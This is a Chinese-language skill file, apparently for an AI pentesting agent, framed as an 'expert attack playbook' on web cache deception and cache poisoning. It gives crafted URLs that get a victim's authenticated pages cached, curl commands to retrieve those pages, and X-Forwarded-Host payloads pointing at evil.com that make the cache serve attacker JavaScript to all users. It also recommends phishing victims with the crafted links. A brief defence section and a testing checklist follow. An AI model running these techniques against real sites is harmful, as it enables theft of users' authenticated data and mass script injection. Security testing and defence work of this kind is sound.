---
name: web-cache-deception
description: >-
  Web 缓存欺骗与投毒——CDN、反向代理或应用缓存因路径混淆或缓存键操纵把敏感认证内容返回他人时用。
category: web
layer: technique
tags: [technique, web, cache, deception]
---

# 技能：Web 缓存欺骗 — 专家攻击剧本

> **加载判据**：Web 缓存欺骗与缓存投毒技术。
### 高级参考

当你需要时，也加载 [CACHE_POISONING_TECHNIQUES.md](./CACHE_POISONING_TECHNIQUES.md)：
- Web Cache Poisoning 与 Web Cache Deception —— 清晰的区别与攻击流程对比
- 未加键的头注入（X-Forwarded-Host、X-Forwarded-Scheme、X-Original-URL、多个 Host 头）
- 未加键的参数注入（utm_content、fbclid、callback、被反射但不在缓存键中的参数）
- Fat GET 缓存投毒（body 参数被反射但不参与键计算）
- 通过分号与重复参数解析差异实现参数伪装（parameter cloaking）
- CDN 特定行为：Cloudflare、CloudFront、Akamai、Varnish、Fastly（缓存键组成、调试头、ESI）
- Vary 头操纵、缓存分区攻击，以及缺失 Vary 的漏洞

## 1. 核心概念

### Web 缓存欺骗（窃取已认证数据）

攻击者诱使受害者通过一个缓存认为是静态资源的 URL 请求其已认证的页面：

```
受害者访问：https://target.com/account/profile/nonexistent.css
→ 应用忽略 "nonexistent.css"，返回 /account/profile（带认证数据）
→ CDN 看到 .css 扩展名 → 缓存该响应
→ 攻击者抓取：https://target.com/account/profile/nonexistent.css
→ CDN 返回缓存的已认证内容 → 攻击者读取受害者数据
```

### Web 缓存投毒（提供恶意内容）

攻击者操纵未加入缓存键的请求组件（头、cookie），使缓存存储恶意响应：

```
GET /page HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com
→ 应用生成：<script src="https://evil.com/js/app.js">
→ 缓存存储该响应
→ 普通用户命中缓存 → 加载攻击者的 JavaScript
```## 2. 缓存欺骗 — 攻击方法论

### 步骤 1：识别可缓存的路径模式

CDN 通常按文件扩展名缓存：

```text
.css  .js  .jpg  .png  .gif  .svg  .ico
.woff .woff2  .ttf  .pdf  .json (有时)
```

### 步骤 2：测试路径混淆

```text
# 在已认证端点后追加静态扩展名：
https://target.com/api/me/info.css
https://target.com/account/profile/x.js
https://target.com/settings/avatar.png
https://target.com/dashboard/data.json

# 路径遍历风格：
https://target.com/account/profile/..%2fstatic/app.css
```

### 步骤 3：验证缓存

```bash
# 以受害者身份请求（已认证）：
curl -H "Cookie: session=VICTIM" https://target.com/account/profile/x.css

# 检查响应头：
# X-Cache: MISS（首次请求）
# Age: 0

# 以攻击者身份再次请求（无认证）：
curl https://target.com/account/profile/x.css

# 检查响应：
# X-Cache: HIT
# 是否包含受害者的已认证内容？ → 存在漏洞
```

### 步骤 4：投递给受害者

通过钓鱼、消息或嵌入将构造好的 URL 发送给受害者：

```
https://target.com/account/profile/tracking.gif
```## 3. 缓存投毒 — 攻击方法论

### 发现未加键的输入

缓存键通常包含：`Host`、URL 路径、查询字符串。

以下通常**不在**缓存键中：`X-Forwarded-Host`、`X-Forwarded-Scheme`、`X-Original-URL`、cookie、自定义头。

```bash
# 测试 X-Forwarded-Host 是否被反射但未加入键：
curl -H "X-Forwarded-Host: evil.com" https://target.com/page
# 若响应包含 evil.com 且被缓存 → 可投毒
```

### 常见的未加键头

```text
X-Forwarded-Host      X-Forwarded-Scheme    X-Forwarded-Proto
X-Original-URL        X-Rewrite-URL         X-Host
X-Forwarded-Server    Forwarded             True-Client-IP
```

### 通过 Host 头进行缓存投毒

```
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

→ 响应：<link href="//evil.com/static/main.css">
→ 被缓存 → 所有用户加载攻击者的 CSS/JS
```

### CRLF 响应拆分 → 缓存投毒（原 `crlf-injection` 正文）

若用户输入进入响应头且响应可缓存，注入的头或响应体会被 CDN/代理提供给所有请求者。判定顺序：① 确认输入确实反射到响应头；② 该响应是否进入缓存、注入输入是否未加入缓存键（见上面的未加键头清单）；③ 用另一客户端不带注入参数重放，看是否命中同一缓存并携带注入内容。命中即按缓存投毒收口；参数编码矩阵与会话固定分支回 [crlf injection](../crlf-injection/SKILL.md)。
## 4. 路径规范化差异

缓存欺骗的关键：**CDN 与应用对路径的规范化方式不同**。

| 组件 | 行为 |
|---|---|
| CDN（Cloudflare、Akamai） | 基于包含扩展名的完整 URL 路径缓存 |
| 应用（Rails、Django、Express） | 可能忽略尾部的路径段或扩展名 |
| 反向代理（Nginx） | 可能在转发前剥离或重写路径 |

```text
# 应用将这些视为等价：
/account/profile
/account/profile/anything
/account/profile/x.css
/account/profile;.css

# CDN 将 .css 视为可缓存的静态资源
→ 不匹配 = 漏洞
```## 5. 真实世界缓存投毒模式

### X-Forwarded-Host → Open Graph / Meta 标签注入

```text
# 目标页面使用 X-Forwarded-Host 生成 meta 标签：
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

# 响应：
<meta property="og:image" content="https://evil.com/assets/logo.png">
# 或者：
<link rel="canonical" href="https://evil.com/">

# 若响应被缓存 → 所有用户都看到 evil.com 引用
# 影响：通过注入 JS 路径实现 XSS、通过 canonical 重定向实现钓鱼、SEO 劫持
```

### 带路径分隔符技巧的缓存欺骗

```text
# 分号（某些框架将其视为路径参数）：
/account/profile;.css

# 编码后的分隔符：
/account/profile%2F.css

# 尾部点/空格：
/account/profile/.css
/account/profile .css
```## 6. 防御

### 针对缓存欺骗

- 仅缓存明确的静态路径（如 `/static/*`、`/assets/*`）
- 绝不要仅根据文件扩展名缓存
- 在已认证端点设置 `Cache-Control: no-store, private`
- 使用 `Vary: Cookie` 防止跨用户缓存命中

### 针对缓存投毒

- 将所有被反射的头纳入缓存键
- 校验并净化 `X-Forwarded-*` 头
- 对动态内容使用 `Cache-Control: no-cache`
- 在 CDN 边缘剥离未知头
## 6. 测试检查清单

```
□ 识别 CDN/缓存层（X-Cache、Age、Via 头）
□ 在已认证 API 端点后追加 .css/.js/.png
□ 检查响应是否被缓存（第二次请求时 X-Cache: HIT）
□ 测试路径分隔符：/x.css、;.css、%2F.css
□ 测试未加键的头：X-Forwarded-Host、X-Original-URL
□ 验证敏感端点上的 Cache-Control 头
□ 检查 Vary 头是否存在
□ 分别在带认证和不带认证的情况下测试
```
